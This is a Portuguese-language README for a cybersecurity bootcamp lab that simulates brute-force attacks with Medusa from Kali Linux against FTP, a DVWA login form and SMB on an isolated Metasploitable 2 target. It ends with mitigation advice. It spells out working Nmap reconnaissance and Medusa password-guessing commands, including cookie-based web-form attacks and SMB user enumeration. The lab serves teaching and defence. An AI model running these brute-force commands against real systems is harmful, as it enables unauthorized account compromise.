# Simulando Ataques de Brute Force com Medusa e Kali Linux

Este repositório apresenta a implementação completa e a documentação do desafio prático do **Bootcamp Santander Cibersegurança (DIO)**. Em um ambiente virtual isolado (*Host-Only*), são simulados ataques de força bruta contra serviços **FTP**, **formulário Web (DVWA)** e **SMB** no **Metasploitable 2**, utilizando **Kali Linux**, **Nmap**, **Medusa** e **smbclient**, além de scripts de automação e recomendações de mitigação.

>  **Aviso Legal e Ético:** Todos os testes, comandos e scripts contidos neste repositório destinam-se **exclusivamente** a fins educacionais em laboratórios controlados e redes isoladas. Nunca execute varreduras ou tentativas de força bruta contra sistemas sem autorização expressa.

---

##  Estrutura do Repositório

```text
brute-force-medusa-kali/
├── README.md
├── .gitignore
├── wordlists/
│   ├── users.txt            # Lista de usuários comuns para teste
│   └── passwords.txt        # Lista de senhas fracas/padrão
├── scripts/
│   ├── setup_check.sh       # Verifica dependências (nmap, medusa, ftp, smbclient)
│   ├── run_labs.sh          # Executa Nmap + Medusa em FTP, SMB e DVWA (opcional)
│   └── check_smb.sh         # Valida compartilhamentos SMB via smbclient
├── docs/
│   ├── GUIA_VIRTUALBOX.md   # Passo a passo para rede isolada Host-Only
│   └── ENTREGA_DIO.txt      # Texto resumido pronto para entrega na plataforma
└── images/
    └── .gitkeep             # Pasta para suas capturas de tela (evidências)
```

---

##  Ambiente e Ferramentas

- **Virtualizador:** Oracle VirtualBox (rede interna *Host-Only* — veja `docs/GUIA_VIRTUALBOX.md`)
- **Máquina Atacante:** Kali Linux
- **Máquina Alvo:** Metasploitable 2 (incluindo DVWA)
- **Ferramentas:** Nmap, Medusa, `ftp`, `smbclient`

---

##  Passo a Passo dos Cenários Práticos

Substitua `<IP_ALVO>` pelo endereço IP do seu Metasploitable 2 na rede *Host-Only*.

### 0. Verificação de Dependências
```bash
chmod +x scripts/*.sh
./scripts/setup_check.sh
```

### 1. Reconhecimento com Nmap
```bash
nmap -p 21,80,139,445 -sV <IP_ALVO>
```

### 2. Força Bruta em FTP (Porta 21)
```bash
medusa -h <IP_ALVO> -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4 -f
# Validação:
ftp <IP_ALVO>
```

### 3. Automação em Formulário Web — DVWA (Porta 80)
1. Acesse `http://<IP_ALVO>/dvwa` no navegador do Kali (`admin` / `password`).
2. Em **DVWA Security**, altere o nível para **Low** e salve.
3. Copie o valor do cookie `PHPSESSID` nas Ferramentas do Desenvolvedor (`F12` → Cookies).
4. Execute:
```bash
medusa -h <IP_ALVO> -U wordlists/users.txt -P wordlists/passwords.txt -M web-form \
  -m FORM:"dvwa/vulnerabilities/brute/:get:username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect." \
  -m COOKIE:"PHPSESSID=<SEU_PHPSESSID>; security=low"
```

### 4. Password Spraying e Validação em SMB (Porta 445)
```bash
# Enumeração opcional de usuários SMB
nmap -p 445 --script smb-enum-users <IP_ALVO>

# Força bruta paralela no SMB
medusa -h <IP_ALVO> -U wordlists/users.txt -P wordlists/passwords.txt -M smbnt -t 4 -f

# Validação de acesso
./scripts/check_smb.sh <IP_ALVO> msfadmin
smbclient //<IP_ALVO>/tmp -U msfadmin
```

### 5. Execução Automatizada via Script
```bash
./scripts/run_labs.sh <IP_ALVO> <SEU_PHPSESSID_OPCIONAL>
```

---

##  Visão Crítica e Limitações Modernas

- **Interfaces Web atuais:** Mecanismos como **tokens CSRF**, **CAPTCHAs**, **rate limiting** e bloqueios dinâmicos (WAF) dificultam ataques automatizados clássicos e podem gerar falsos-positivos no Medusa.
- **Importância dos fundamentos:** Mesmo na era da IA e do MFA, compreender a lógica de tentativa e erro, enumeração e análise de logs é essencial tanto para *Red Team* quanto para *Blue Team*.

---

##  Recomendações de Mitigação

- **Política de senhas fortes:** proibir senhas padrão/comuns e exigir complexidade adequada.
- **Autenticação de Múltiplos Fatores (MFA):** protege a conta mesmo em caso de comprometimento da senha.
- **Account Lockout e Rate Limiting:** limitar tentativas consecutivas por usuário e por IP.
- **Hardening de serviços:** desativar protocolos inseguros (FTP em texto claro, SMBv1) e compartilhamentos anônimos.
- **Monitoramento e alertas:** usar **Fail2ban** / **SIEM** para detectar e bloquear falhas repetidas de autenticação.

---

##  Evidências (Screenshots)
capturas na pasta `images/`:
- `images/01-nmap-scan.png`
- `images/02-medusa-ftp.png`
- `images/03-medusa-dvwa.png`
- `images/04-medusa-smb.png`
- `images/05-smbclient-acesso.png`

---

## 📚 Referências
- [Kali Linux – Site Oficial](https://www.kali.org/)
- [Medusa – Documentação](http://foofus.net/goons/jmk/medusa/medusa.html)
- [Nmap – Manual Oficial](https://nmap.org/docs.html)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
